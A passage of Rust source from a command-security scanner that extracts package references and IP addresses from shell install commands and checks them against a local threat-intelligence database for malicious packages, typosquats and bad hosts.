use std::net::Ipv4Addr;

use crate::extract::ExtractedUrl;
use crate::threatdb::{self, Ecosystem, PackageThreatAssessment, ThreatDb};
use crate::tokenize::{Segment, ShellType};
use crate::verdict::{Evidence, Finding, RuleId, Severity};
use crate::version_intent::VersionIntent;

/// A reference to a package extracted from a shell command.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PackageRef {
    pub ecosystem: Ecosystem,
    /// The canonical target package used for every security lookup.
    pub name: String,
    /// User-facing npm alias, when the command addressed `name@npm:target`.
    /// This must never participate in threat-DB or reputation decisions.
    pub alias: Option<String>,
    /// How the version was expressed. An unpinned install is `Unspecified`; an
    /// unparsed range is a `Constraint` and is treated as unresolved, never
    /// silently as an exact pin.
    pub version: VersionIntent,
}

/// Split a `name<sep>version` string (e.g. `serde@1.0`) into a name and an
/// explicit [`VersionIntent`]. The version part is interpreted as an explicit
/// single token (exact pin if plain, unresolved constraint otherwise).
fn split_name_version(
    s: &str,
    sep: char,
    parse: fn(&str) -> VersionIntent,
) -> (&str, VersionIntent) {
    if let Some(pos) = s.find(sep) {
        let name = &s[..pos];
        let ver = &s[pos + 1..];
        (name, parse(ver))
    } else {
        (s, VersionIntent::Unspecified)
    }
}

/// Build a [`VersionIntent`] from an optional explicit version token; `None`
/// (and empty) becomes [`Unspecified`](VersionIntent::Unspecified).
fn maven_intent_from_opt_token(token: Option<&str>) -> VersionIntent {
    match token {
        Some(v) => VersionIntent::from_maven_version(v),
        None => VersionIntent::Unspecified,
    }
}

/// The outcome of package extraction, including whether the list is COMPLETE.
///
/// The bare `Vec<PackageRef>` has no way to say "there were more". A consumer
/// that assesses only what it was handed and reports a clean verdict is
/// asserting something the extractor never promised, so any consumer whose
/// output is a security decision must read [`Self::truncated`] and disclose it.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ExtractedPackages {
    pub packages: Vec<PackageRef>,
    /// True when a per-invocation cap cut the list (see
    /// [`crate::npm_command::NpmInvocation::truncated`]). The retained packages
    /// are a deterministic ordered prefix.
    pub truncated: bool,
}

/// POSIX compatibility entry point for callers that already tokenize without a
/// shell parameter.
pub fn extract_packages(segments: &[Segment]) -> Vec<PackageRef> {
    extract_packages_for_shell(segments, ShellType::Posix)
}

/// [`extract_packages`] with the completeness flag retained.
pub fn extract_packages_detail(segments: &[Segment]) -> ExtractedPackages {
    extract_packages_detail_for_shell(segments, ShellType::Posix)
}

/// Extract package references from tokenized shell segments. Recognizes
/// install/add commands for the Python and npm families, cargo, gem, bundler,
/// go, composer, dotnet, deno, Maven, and Gradle; skips flags and known
/// non-package arguments.
///
/// Command identity is resolved through the same wrapper resolver used by the
/// URL and command rules, then normalized using the selected shell. This keeps
/// `sudo pip ...`, `env npm ...`, Windows paths, and platform launcher suffixes
/// on the same threat-intelligence path as their bare forms.
pub fn extract_packages_for_shell(segments: &[Segment], shell: ShellType) -> Vec<PackageRef> {
    extract_packages_detail_for_shell(segments, shell).packages
}

/// [`extract_packages_for_shell`] with the completeness flag retained. Use this
/// wherever the result feeds a verdict.
pub fn extract_packages_detail_for_shell(
    segments: &[Segment],
    shell: ShellType,
) -> ExtractedPackages {
    let mut packages = Vec::new();
    let mut truncated = false;

    for seg in segments {
        // Remove only operators belonging to the original outer shell. This
        // must precede wrapper resolution: `env -S` produces literal argv,
        // where a `>` argument remains data and cannot consume the next package.
        let outer = if matches!(shell, ShellType::Posix | ShellType::Fish)
            && seg
                .args
                .iter()
                .any(|arg| crate::escalation::shell_redirection_token(arg).is_some())
            && segment_has_original_shell_arguments(seg, shell)
        {
            let mut filtered = seg.clone();
            let mut skip_target = false;
            filtered.args.retain(|arg| {
                if skip_target {
                    skip_target = false;
                    return false;
                }
                if let Some(separate) = crate::escalation::shell_redirection_token(arg) {
                    skip_target = separate;
                    return false;
                }
                true
            });
            Some(filtered)
        } else {
            None
        };
        let (resolved_command, resolved_args) =
            match crate::extract::resolve_wrapped_command_for_shell(
                outer.as_ref().unwrap_or(seg),
                shell,
            ) {
                Some(resolved) => resolved,
                None => continue,
            };

        let cmd_name = package_command_name(&resolved_command, shell);
        let args: Vec<String> = resolved_args
            .iter()
            .map(|arg| crate::rules::command::normalize_shell_token(arg, shell))
            .collect();

        // The npm family has one grammar for every consumer; this module owns
        // no private copy of it. See `crate::npm_command`.
        if let Some(launcher) = crate::npm_command::NpmLauncher::from_basename(&cmd_name) {
            let invocation = crate::npm_command::parse_resolved(launcher, &args);
            truncated |= invocation.truncated;
            packages.extend(invocation.explicit_packages);
            continue;
        }

        if crate::python_command::extract(&cmd_name, &args, &mut packages) {
            continue;
        }

        match cmd_name.as_str() {
            "cargo" => {
                extract_cargo_packages(&args, &mut packages);
            }
            "gem" => {
                extract_gem_packages(&args, GEM_INSTALL, &mut packages);
            }
            "bundle" | "bundler" => {
                extract_gem_packages(&args, &["add"], &mut packages);
            }
            "deno" => {
                extract_deno_packages(&args, &mut packages);
            }
            "go" => {
                extract_go_packages(&args, &mut packages);
            }
            "composer" => {
                extract_composer_packages(&args, &mut packages);
            }
            "dotnet" => {
                extract_dotnet_packages(&args, &mut packages);
            }
            "mvn" | "mvnw" | "gradle" | "gradlew" => {
                extract_maven_packages(&args, &mut packages);
            }
            _ => {}
        }
    }

    ExtractedPackages {
        packages,
        truncated,
    }
}

/// Synthetic/resolved segments can carry literal argv that resembles shell
/// syntax. Only the original single-command lexical view grants permission to
/// remove redirection words. Failure keeps all argv available for inspection.
fn segment_has_original_shell_arguments(segment: &Segment, shell: ShellType) -> bool {
    let parsed = crate::tokenize::tokenize(&segment.raw, shell);
    matches!(parsed.as_slice(), [original]
        if original.command == segment.command && original.args == segment.args)
}

const MAX_EXECUTABLE_PACKAGE_DEPTH: usize = 8;

/// `(segment, shell, best_effort)`: a segment of a best-effort body (a fish
/// wrapper child, see `crate::extract::ExecutableBody::best_effort`) adds its
/// packages but never an analysis gap.
type PackageSegment = (Segment, ShellType, bool);

fn collect_executable_segments(
    input: &str,
    shell: ShellType,
    depth: usize,
    best_effort: bool,
    segments: &mut Vec<PackageSegment>,
) {
    let execution_view = crate::extract::shell_execution_view(input, shell);
    segments.extend(
        crate::tokenize::tokenize(execution_view.as_ref(), shell)
            .into_iter()
            .map(|segment| (segment, shell, best_effort)),
    );
    if depth >= MAX_EXECUTABLE_PACKAGE_DEPTH {
        return;
    }
    for body in crate::extract::executable_substitution_scan(input, shell).bodies {
        collect_executable_segments(
            &body.input,
            body.shell,
            depth + 1,
            best_effort || body.best_effort,
            segments,
        );
    }
}

/// Extract package references from every statically visible executable body,
/// preserving each child wrapper's effective shell.
pub(crate) fn extract_packages_from_input(input: &str, shell: ShellType) -> Vec<PackageRef> {
    let mut segments = Vec::new();
    collect_executable_segments(input, shell, 0, false, &mut segments);
    let mut packages = Vec::new();
    for (segment, segment_shell, _) in segments {
        packages.extend(extract_packages_for_shell(&[segment], segment_shell));
    }
    packages
}

/// The truncation-disclosing finding for a package list that hit the grammar's
/// cap. Budget exhaustion is surfaced the way the rest of the engine surfaces
/// it (see [`RuleId::AnalysisIncomplete`] in `rules::command`): the unexamined
/// remainder is reported, never treated as clean.
fn truncated_package_list_finding() -> Finding {
    Finding {
        rule_id: RuleId::AnalysisIncomplete,
        severity: Severity::High,
        title: "Package list exceeded the analysis budget".to_string(),
        description: format!(
            "The command names more than {} distinct packages in a single invocation, or its \
             options can be read in more ways than Tirith follows. Tirith assessed the packages \
             it found first and cannot vouch for the rest, so the command is reported as \
             incompletely analyzed instead of clean. Split it into smaller commands with fewer \
             options to have every package assessed.",
            crate::npm_command::MAX_PACKAGES_PER_INVOCATION
        ),
        evidence: vec![Evidence::CommandPattern {
            pattern: "bounded package-extraction budget exhausted".to_string(),
            matched: "package operands omitted after the extraction cap".to_string(),
        }],
        human_view: None,
        agent_view: None,
        mitre_id: None,
        custom_rule_id: None,
    }
}

/// Return a normalized package-manager launcher name. Lives in
/// [`crate::npm_command`] so the npm family and every other ecosystem strip
/// wrappers, directories and platform executable suffixes identically.
fn package_command_name(command: &str, shell: ShellType) -> String {
    crate::npm_command::launcher_basename(command, shell)
}

/// The long options of `cargo binstall` that take no value. The values of the
/// others include a GitHub token and mirror credentials, and a crate name is
/// sent to the lookup services. So the word after an option that is not listed
/// here is never taken for a crate.
const BINSTALL_FLAGS: [&str; 24] = [
    "--all-features",
    "--allow-insecure-http",
    "--continue-on-failure",
    "--disable-telemetry",
    "--dry-run",
    "--force",
    "--help",
    "--json-output",
    "--list",
    "--locked",
    "--markdown-help",
    "--no-cleanup",
    "--no-confirm",
    "--no-default-features",
    "--no-discover-github-token",
    "--no-symlinks",
    "--no-track",
    "--only-signed",
    "--prune",
    "--quiet",
    "--secure",
    "--self-install",
    "--skip-signatures",
    "--verbose",
];

fn extract_cargo_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    let Some(start) = args.iter().position(|arg| {
        ["install", "add", "binstall"]
            .iter()
            .any(|name| arg.eq_ignore_ascii_case(name))
    }) else {
        return;
    };
    // `cargo install` takes a plain version literally. For the others it is a
    // requirement that newer releases satisfy too.
    let parse = if args[start].eq_ignore_ascii_case("install") {
        VersionIntent::from_cargo_install_version
    } else {
        VersionIntent::from_cargo_version
    };
    let binstall = args[start].eq_ignore_ascii_case("binstall");
    let first = packages.len();
    let mut version = None;
    let mut iter = args[start + 1..].iter();
    while let Some(arg) = iter.next() {
        let (option, attached) = match arg.split_once('=') {
            Some((option, value)) if arg.starts_with("--") => (option, Some(value)),
            _ => (arg.as_str(), None),
        };
        if arg.starts_with('-') {
            let takes_value = if binstall {
                option.len() > 2 && option.starts_with("--") && !BINSTALL_FLAGS.contains(&option)
            } else {
                matches!(
                    option,
                    "--version"
                        | "--vers"
                        | "--git"
                        | "--branch"
                        | "--tag"
                        | "--rev"
                        | "--path"
                        | "--registry"
                        | "--index"
                        | "--features"
                        | "-F"
                        | "--target"
                        | "--target-dir"
                        | "--root"
                        | "--jobs"
                        | "-j"
                        | "--rename"
                        | "--package"
                        | "-p"
                        | "--manifest-path"
                        | "--profile"
                        | "--bin"
                        | "--example"
                        | "--color"
                        | "--config"
                        | "--message-format"
                        | "--base"
                        | "-m"
                        | "-Z"
                )
            };
            let value = attached.or_else(|| {
                takes_value
                    .then(|| iter.next().map(String::as_str))
                    .flatten()
            });
            if matches!(option, "--version" | "--vers") {
                version = value;
            }
            continue;
        }

        // git URLs and local paths aren't crates.io packages.
        if arg.contains("://") || arg.starts_with('.') || arg.contains('/') {
            continue;
        }

        let (name, version) = split_name_version(arg, '@', parse);

        if !name.is_empty() {
            packages.push(PackageRef {
                ecosystem: Ecosystem::Crates,
                name: name.to_string(),
                alias: None,
                version,
            });
        }
    }
    // `--version` can stand before or after the crate it belongs to.
    if let Some(version) = version {
        for package in &mut packages[first..] {
            if matches!(package.version, VersionIntent::Unspecified) {
                package.version = parse(version);
            }
        }
    }
}

/// RubyGems accepts a short form of a command.
const GEM_INSTALL: &[&str] = &["install", "i", "in", "ins", "inst", "insta", "instal"];

fn extract_gem_packages(args: &[String], subcommands: &[&str], packages: &mut Vec<PackageRef>) {
    let Some(start) = args.iter().position(|arg| {
        subcommands
            .iter()
            .any(|subcommand| arg.eq_ignore_ascii_case(subcommand))
    }) else {
        return;
    };
    let first = packages.len();
    let mut version = None;
    let mut iter = args[start + 1..].iter();
    while let Some(arg) = iter.next() {
        if arg == "--" {
            // The rest goes to the build of the extension.
            break;
        }
        if arg.starts_with('-') {
            let (option, attached) = match arg.split_once('=') {
                Some((option, value)) => (option, Some(value)),
                None => (arg.as_str(), None),
            };
            let takes_value = matches!(
                option,
                "--version"
                    | "-v"
                    | "--source"
                    | "-s"
                    | "--platform"
                    | "--install-dir"
                    | "-i"
                    | "--bindir"
                    | "-n"
                    | "--trust-policy"
                    | "-P"
                    | "--http-proxy"
                    | "-p"
                    | "--build-root"
                    | "--build-jobs"
                    | "-j"
                    | "--bulk-threshold"
                    | "-B"
                    | "--without"
                    | "--key"
                    | "--config-file"
                    | "--target-rbconfig"
                    | "--document"
                    | "--group"
                    | "-g"
                    | "--require"
                    | "-r"
                    | "--git"
                    | "--github"
                    | "--branch"
                    | "--ref"
                    | "--glob"
                    | "--path"
            ) && !(option == "-r" && subcommands == GEM_INSTALL);
            let value = attached.or_else(|| {
                takes_value
                    .then(|| iter.next().map(String::as_str))
                    .flatten()
            });
            match option {
                "--version" | "-v" => version = value,
                // `bundle add NAME --git URL` takes nothing from the registry.
                "--git" | "--github" | "--path" => {
                    packages.truncate(first);
                    return;
                }
                _ => {}
            }
            continue;
        }

        // `gem install rails:7.0` form (also accepts bare name).
        let (name, version) = split_name_version(arg, ':', VersionIntent::from_gem_version);

        if !name.is_empty() && !name.contains(['/', '\\']) && !name.ends_with(".gem") {
            packages.push(PackageRef {
                ecosystem: Ecosystem::RubyGems,
                name: name.to_string(),
                alias: None,
                version,
            });
        }
    }
    // `--version` can stand before or after the gem it belongs to.
    if let Some(version) = version {
        for package in &mut packages[first..] {
            if matches!(package.version, VersionIntent::Unspecified) {
                package.version = VersionIntent::from_gem_version(version);
            }
        }
    }
}

/// The options of `go get`, `go install` and `go run` that take the next word.
const GO_VALUE_OPTIONS: &[&str] = &[
    "C",
    "asmflags",
    "buildmode",
    "compiler",
    "covermode",
    "coverpkg",
    "exec",
    "gccgoflags",
    "gcflags",
    "installsuffix",
    "ldflags",
    "mod",
    "modfile",
    "o",
    "overlay",
    "p",
    "pgo",
    "pkgdir",
    "tags",
    "toolexec",
];

fn extract_go_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    let mut subcommand = None;
    let mut iter = args.iter();
    while let Some(arg) = iter.next() {
        if arg.starts_with('-') {
            if GO_VALUE_OPTIONS.contains(&arg.trim_start_matches('-')) {
                iter.next();
            }
            continue;
        }
        let Some(subcommand) = &subcommand else {
            subcommand = ["get", "install", "run"]
                .into_iter()
                .find(|name| arg.eq_ignore_ascii_case(name));
            continue;
        };
        let runs = *subcommand == "run";
        // `go run` fetches a program only when it names a version.
        if arg.starts_with(['.', '/']) || (runs && !arg.contains('@')) {
            if runs {
                return;
            }
            continue;
        }

        // `go get github.com/user/pkg@v1.2.3` form.
        let (name, version) = split_name_version(arg, '@', VersionIntent::from_go_version);

        if !name.is_empty() {
            packages.push(PackageRef {
                ecosystem: Ecosystem::Go,
                name: name.to_string(),
                alias: None,
                version,
            });
        }
        if runs {
            // The rest are the arguments of the program.
            return;
        }
    }
}

fn extract_composer_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    let first = packages.len();
    let mut found_require = false;
    let mut iter = args.iter();
    while let Some(arg) = iter.next() {
        if arg.starts_with('-') {
            if matches!(
                arg.as_str(),
                "-d" | "--working-dir"
                    | "--repository"
                    | "--prefer-install"
                    | "--ignore-platform-req"
                    | "--audit-format"
                    | "--apcu-autoloader-prefix"
            ) {
                iter.next();
            }
            continue;
        }
        if !found_require {
            found_require = arg.eq_ignore_ascii_case("require");
            continue;
        }

        // `composer require vendor/package:^1.0` form.
        let (name, version) = split_name_version(arg, ':', VersionIntent::from_composer_version);

        if name.contains('/') {
            packages.push(PackageRef {
                ecosystem: Ecosystem::Packagist,
                name: name.to_string(),
                alias: None,
                version,
            });
        } else if let Some(last) = packages[first..].last_mut() {
            // `vendor/package ^1.0`. A package without a vendor is PHP itself
            // or one of its extensions.
            if matches!(last.version, VersionIntent::Unspecified)
                && !arg.starts_with(|first: char| first.is_ascii_alphabetic())
            {
                last.version = VersionIntent::from_composer_version(arg);
            }
        }
    }
}

/// `dotnet add package NAME`, `dotnet package add NAME`, `dotnet tool install
/// NAME`.
fn extract_dotnet_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    let first = packages.len();
    let mut iter = args.iter();
    let mut seen: Vec<String> = Vec::new();
    // `dotnet add [PROJECT] package <name>`
    let is_install = |seen: &[String]| {
        let last = seen.last().map(String::as_str);
        let has = |name: &str| seen.iter().any(|word| word == name);
        match last {
            Some("package") => has("add"),
            Some("add") => has("package"),
            Some("install") => has("tool"),
            _ => false,
        }
    };
    while let Some(arg) = iter.next() {
        if !is_install(&seen) {
            seen.push(arg.to_ascii_lowercase());
            continue;
        }
        if arg.starts_with('-') {
            let lower = arg.to_ascii_lowercase();
            if lower == "--version" || lower == "-v" {
                if let (Some(version), Some(last)) = (iter.next(), packages[first..].last_mut()) {
                    if matches!(last.version, VersionIntent::Unspecified) {
                        last.version = VersionIntent::from_nuget_version(version);
                    }
                }
            } else if matches!(
                lower.as_str(),
                "--source"
                    | "-s"
                    | "--add-source"
                    | "--framework"
                    | "-f"
                    | "--project"
                    | "--file"
                    | "--package-directory"
                    | "--tool-path"
                    | "--tool-manifest"
                    | "--configfile"
                    | "--arch"
                    | "-a"
            ) {
                iter.next();
            }
            continue;
        }

        let (name, version) = split_name_version(arg, '@', VersionIntent::from_nuget_version);
        packages.push(PackageRef {
            ecosystem: Ecosystem::NuGet,
            name: name.to_string(),
            alias: None,
            version,
        });
    }
}

/// `deno add npm:chalk@5`: only an `npm:` name is one of the npm registry.
fn extract_deno_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    let Some(at) = args.iter().position(|arg| !arg.starts_with('-')) else {
        return;
    };
    // `deno npm:chalk` runs it.
    let (runs_one, rest) = match args[at].as_str() {
        "add" | "cache" | "i" | "install" => (false, &args[at + 1..]),
        "compile" | "run" | "serve" | "x" => (true, &args[at + 1..]),
        word if is_deno_script(word) => (true, &args[at..]),
        _ => return,
    };
    let mut before = "";
    for arg in rest {
        // An option whose value looks like a script.
        let is_value = matches!(
            before,
            "-c" | "--cert"
                | "--config"
                | "--exclude"
                | "--import"
                | "--import-map"
                | "--include"
                | "--location"
                | "-o"
                | "--output"
                | "--preload"
                | "--require"
        );
        before = arg;
        let package = arg.strip_prefix("npm:");
        packages.extend(package.and_then(crate::npm_command::parse_npm_package_spec));
        // What follows is for the script. A word that may be the value of an
        // option does not end the search.
        if runs_one && !is_value && is_deno_script(arg) || arg == "--" {
            break;
        }
    }
}

fn is_deno_script(word: &str) -> bool {
    let lower = word.to_ascii_lowercase();
    !word.starts_with('-')
        && (["npm:", "jsr:", "http://", "https://", "file://"]
            .iter()
            .any(|scheme| lower.starts_with(scheme))
            || [
                ".ts", ".mts", ".cts", ".tsx", ".js", ".mjs", ".cjs", ".jsx", ".wasm",
            ]
            .iter()
            .any(|extension| lower.ends_with(extension)))
}

/// Extract Maven/Gradle dependency coordinates from command arguments.
///
/// Handles `mvn dependency:get -Dartifact=group:artifact:version` and
/// `gradle` dependency notation `group:artifact:version`.
fn extract_maven_packages(args: &[String], packages: &mut Vec<PackageRef>) {
    for arg in args {
        // mvn form: `-Dartifact=group:artifact:version[:packaging[:classifier]]`.
        if let Some(coord) = arg.strip_prefix("-Dartifact=") {
            let parts: Vec<&str> = coord.splitn(4, ':').collect();
            if parts.len() >= 2 {
                let name = format!("{}:{}", parts[0], parts[1]);
                let version = maven_intent_from_opt_token(parts.get(2).copied());
                packages.push(PackageRef {
                    ecosystem: Ecosystem::Maven,
                    name,
                    alias: None,
                    version,
                });
            }
            continue;
        }

        if arg.starts_with('-') {
            continue;
        }

        // Gradle dependency notation: `group:artifact:version`. Requiring all
        // three components also keeps Maven lifecycle goals such as
        // `dependency:get` from being misclassified as package coordinates.
        let parts: Vec<&str> = arg.splitn(4, ':').collect();
        if parts.len() >= 3 && !parts[0].is_empty() && !parts[1].is_empty() && !parts[2].is_empty()
        {
            let name = format!("{}:{}", parts[0], parts[1]);
            let version = maven_intent_from_opt_token(parts.get(2).copied());
            packages.push(PackageRef {
                ecosystem: Ecosystem::Maven,
                name,
                alias: None,
                version,
            });
        }
    }
}

/// Extract an IPv4 address from a shell token: bare, `user@IP`, `IP:port`,
/// `user@IP:port`. Does NOT match IPv6, non-IP text, or IPs inside URLs (those
/// are handled by URL extraction).
pub fn extract_ipv4_from_token(token: &str) -> Option<Ipv4Addr> {
    extract_ipv4_from_token_for_shell(token, ShellType::Posix)
}

/// Shell-aware form used by the engine. Keeping the POSIX compatibility helper
/// above avoids forcing callers that already hold normalized tokens to invent a
/// shell while ensuring command analysis follows the selected shell's quoting
/// and escaping rules.
pub fn extract_ipv4_from_token_for_shell(token: &str, shell: ShellType) -> Option<Ipv4Addr> {
    let normalized = crate::rules::command::normalize_shell_token(token.trim(), shell);
    let after_at = if let Some(at_pos) = normalized.rfind('@') {
        &normalized[at_pos + 1..]
    } else {
        normalized.as_str()
    };

    // Only strip a trailing `:NNNN`; anything else after `:` is likely an IPv6
    // literal we shouldn't touch.
    let ip_str = if let Some(colon_pos) = after_at.rfind(':') {
        let after_colon = &after_at[colon_pos + 1..];
        if !after_colon.is_empty() && after_colon.chars().all(|c| c.is_ascii_digit()) {
            &after_at[..colon_pos]
        } else {
            after_at
        }
    } else {
        after_at
    };

    // Some formats wrap with `[...]`.
    let ip_str = ip_str.trim_matches(|c| c == '[' || c == ']');

    ip_str.parse::<Ipv4Addr>().ok()
}

/// Map threat-DB confidence to finding severity. `pub(crate)` so the ecosystem
/// scan path (A1e) maps an `ExactMatch` to the same severity as this command path.
pub(crate) fn confidence_to_severity(c: threatdb::Confidence) -> Severity {
    match c {
        threatdb::Confidence::Confirmed => Severity::Critical,
        threatdb::Confidence::Medium => Severity::Medium,
        threatdb::Confidence::Low => Severity::Medium,
    }
}

fn hostname_rule_for_source(source: threatdb::ThreatSource) -> (RuleId, Severity, &'static str) {
    match source {
        threatdb::ThreatSource::Urlhaus => (
            RuleId::ThreatMaliciousUrl,
            Severity::High,
            "malicious hostname",
        ),
        threatdb::ThreatSource::PhishingArmy | threatdb::ThreatSource::PhishTank => (
            RuleId::ThreatPhishingUrl,
            Severity::High,
            "phishing hostname",
        ),
        threatdb::ThreatSource::ThreatFoxIoc => {
            (RuleId::ThreatThreatFoxIoc, Severity::High, "IOC hostname")
        }
        // An automatic list that nobody reviewed name by name must not block.
        threatdb::ThreatSource::EmergingThreats => (
            RuleId::ThreatMaliciousUrl,
            Severity::Medium,
            "hostname on a malware watch list",
        ),
        // Enumerated explicitly (no `_` arm) so the compiler flags any new variant.
        threatdb::ThreatSource::OssfMalicious
        | threatdb::ThreatSource::DatadogMalicious
        | threatdb::ThreatSource::FeodoTracker
        | threatdb::ThreatSource::EcosystemsTyposquat
        | threatdb::ThreatSource::CisaKev
        | threatdb::ThreatSource::FireholIp
        | threatdb::ThreatSource::TorExit
        | threatdb::ThreatSource::ExfilEndpoint
        | threatdb::ThreatSource::GithubAdvisory
        | threatdb::ThreatSource::RustSec
        | threatdb::ThreatSource::DigitalSide => (
            RuleId::ThreatMaliciousUrl,
            Severity::High,
            "malicious hostname",
        ),
    }
}

fn ip_rule_for_source(source: threatdb::ThreatSource) -> (RuleId, Severity, &'static str) {
    match source {
        threatdb::ThreatSource::TorExit => {
            (RuleId::ThreatTorExitNode, Severity::Medium, "Tor exit node")
        }
        threatdb::ThreatSource::ThreatFoxIoc => {
            (RuleId::ThreatThreatFoxIoc, Severity::High, "IOC IP")
        }
        // Enumerated explicitly (no `_` arm) so the compiler flags any new variant.
        threatdb::ThreatSource::OssfMalicious
        | threatdb::ThreatSource::DatadogMalicious
        | threatdb::ThreatSource::FeodoTracker
        | threatdb::ThreatSource::EcosystemsTyposquat
        | threatdb::ThreatSource::CisaKev
        | threatdb::ThreatSource::Urlhaus
        | threatdb::ThreatSource::PhishingArmy
        | threatdb::ThreatSource::PhishTank
        | threatdb::ThreatSource::FireholIp
        | threatdb::ThreatSource::ExfilEndpoint
        | threatdb::ThreatSource::GithubAdvisory
        | threatdb::ThreatSource::RustSec
        | threatdb::ThreatSource::EmergingThreats
        | threatdb::ThreatSource::DigitalSide => {
            (RuleId::ThreatMaliciousIp, Severity::High, "malicious IP")
        }
    }
}

/// Which unresolved shape produced a [`RuleId::ThreatUnresolvedMaliciousPackage`].
#[derive(Debug, Clone, Copy)]
enum UnresolvedKind {
    /// No definite version (unpinned install, or a constraint/affected version
    /// outside the supported subset).
    Unresolved,
    /// A constraint that provably overlaps the affected versions.
    ConstraintIntersects,
}

fn package_display_name(pkg: &PackageRef) -> String {
    match &pkg.alias {
        Some(alias) => format!("{alias} (npm alias for {})", pkg.name),
        None => pkg.name.clone(),
    }
}

/// Build the Medium/Warn finding for a malicious-package name whose installed
/// version could not be resolved to a definite hit. Advises pinning to a known
/// non-affected version (the install-path resolution note).
fn unresolved_package_finding(
    pkg: &PackageRef,
    summary: &threatdb::ThreatMatchSummary,
    affected_versions: &[String],
    kind: UnresolvedKind,
) -> Finding {
    let display_name = package_display_name(pkg);
    let affected_list = if affected_versions.is_empty() {
        "unknown".to_string()
    } else {
        affected_versions.join(", ")
    };
    let request_desc = match kind {
        UnresolvedKind::Unresolved => match &pkg.version {
            VersionIntent::Unspecified => "No version was pinned".to_string(),
            VersionIntent::Constraint { raw, .. } => {
                format!("The constraint '{raw}' could not be fully resolved")
            }
            // Exact/Resolved never reach the unresolved path.
            other => format!("The request '{other:?}' could not be resolved"),
        },
        UnresolvedKind::ConstraintIntersects => match pkg.version.constraint_raw() {
            Some(raw) => format!("The constraint '{raw}' overlaps the affected versions"),
            None => "The request overlaps the affected versions".to_string(),
        },
    };
    Finding {
        rule_id: RuleId::ThreatUnresolvedMaliciousPackage,
        severity: Severity::Medium,
        title: format!(
            "Unresolved malicious {} package: {}",
            pkg.ecosystem, display_name
        ),
        description: format!(
            "Package '{}' in {} is flagged as malicious by {} for specific versions \
             ({affected_list}). {request_desc}, so the resolver might install an affected \
             version. Pin an exact non-affected version (or choose a different package) to \
             clear this warning.",
            display_name, pkg.ecosystem, summary.source_label,
        ),
        evidence: vec![Evidence::ThreatIntel {
            source: summary.source_label.clone(),
            threat_type: "unresolved_malicious_package".to_string(),
            confidence: summary.confidence,
            reference: summary.reference_url.clone(),
        }],
        human_view: None,
        agent_view: None,
        mitre_id: None,
        custom_rule_id: None,
    }
}

/// Check input against the local threat intelligence database. Fail-open: a
/// `None` db returns no findings. All lookups are in-memory, no network I/O.
pub fn check(
    input: &str,
    shell: ShellType,
    extracted: &[ExtractedUrl],
    db: Option<&ThreatDb>,
) -> Vec<Finding> {
    check_with(input, shell, extracted, || db)
}

/// [`check`] with a database that is only asked for when the input names a
/// package, an address or an IP. Opening it means verifying the signature of
/// the whole file, which takes longer than analyzing an ordinary command.
pub(crate) fn check_with<'db>(
    input: &str,
    shell: ShellType,
    extracted: &[ExtractedUrl],
    db: impl FnOnce() -> Option<&'db ThreatDb>,
) -> Vec<Finding> {
    let mut executable_segments = Vec::new();
    collect_executable_segments(input, shell, 0, false, &mut executable_segments);
    let mut packages = Vec::new();
    let mut truncated = false;
    for (segment, segment_shell, best_effort) in &executable_segments {
        let extracted =
            extract_packages_detail_for_shell(std::slice::from_ref(segment), *segment_shell);
        truncated |= extracted.truncated && !best_effort;
        packages.extend(extracted.packages);
    }
    // IP literals in command tokens (ssh/scp/nc and friends).
    let argument_ips: Vec<std::net::Ipv4Addr> = executable_segments
        .iter()
        .flat_map(|(segment, segment_shell, _)| {
            segment
                .args
                .iter()
                .filter_map(|arg| extract_ipv4_from_token_for_shell(arg, *segment_shell))
        })
        .collect();

    if !truncated && packages.is_empty() && extracted.is_empty() && argument_ips.is_empty() {
        return Vec::new();
    }
    let Some(db) = db() else {
        return Vec::new(); // fail-open: no DB → no findings
    };

    let mut findings = Vec::new();
    // A partial package list must not read as a complete assessment. Emitted
    // before the per-package findings so the disclosure survives even when
    // every retained package is clean.
    if truncated {
        findings.push(truncated_package_list_finding());
    }

    for pkg in &packages {
        let db_eco = pkg.ecosystem;
        let display_name = package_display_name(pkg);

        match db.assess_package(db_eco, &pkg.name, &pkg.version) {
            PackageThreatAssessment::ExactMatch(summary) => {
                findings.push(Finding {
                    rule_id: RuleId::ThreatMaliciousPackage,
                    severity: confidence_to_severity(summary.confidence),
                    title: format!(
                        "Known malicious {} package: {}",
                        pkg.ecosystem, display_name
                    ),
                    description: format!(
                        "Package '{}' in {} is flagged as malicious by {}. {}",
                        display_name,
                        pkg.ecosystem,
                        summary.source_label,
                        if summary.all_versions_malicious {
                            "All versions are affected."
                        } else {
                            "Specific version(s) affected."
                        }
                    ),
                    evidence: vec![Evidence::ThreatIntel {
                        source: summary.source_label.clone(),
                        threat_type: "malicious_package".to_string(),
                        confidence: summary.confidence,
                        reference: summary.reference_url.clone(),
                    }],
                    human_view: None,
                    agent_view: None,
                    mitre_id: None,
                    custom_rule_id: None,
                });
                // A confirmed exact hit suffices — skip the weaker name-similarity
                // checks for this package.
                continue;
            }
            PackageThreatAssessment::ConstraintIntersectsAffected {
                summary,
                affected_versions,
            } => {
                findings.push(unresolved_package_finding(
                    pkg,
                    &summary,
                    &affected_versions,
                    UnresolvedKind::ConstraintIntersects,
                ));
                // Do NOT short-circuit: the name may ALSO be a typosquat or near
                // a popular package, so fall through to those checks.
            }
            PackageThreatAssessment::Unresolved {
                summary,
                affected_versions,
                ..
            } => {
                findings.push(unresolved_package_finding(
                    pkg,
                    &summary,
                    &affected_versions,
                    UnresolvedKind::Unresolved,
                ));
                // Fall through (see above).
            }
            // A proven exclusion or no record: nothing to add; the name-shape
            // checks below still run.
            PackageThreatAssessment::ConstraintExcludesAffected
            | PackageThreatAssessment::NoRecord => {}
        }

        if let Some(t) = db.check_typosquat(db_eco, &pkg.name) {
            findings.push(Finding {
                rule_id: RuleId::ThreatPackageTyposquat,
                severity: Severity::High,
                title: format!("Confirmed typosquat: {} → {}", display_name, t.target_name),
                description: format!(
                    "Package '{}' in {} is a confirmed typosquat of '{}' \
                     (source: ecosyste.ms typosquatting dataset).",
                    display_name, pkg.ecosystem, t.target_name
                ),
                evidence: vec![Evidence::ThreatIntel {
                    source: "ecosyste.ms Typosquats".to_string(),
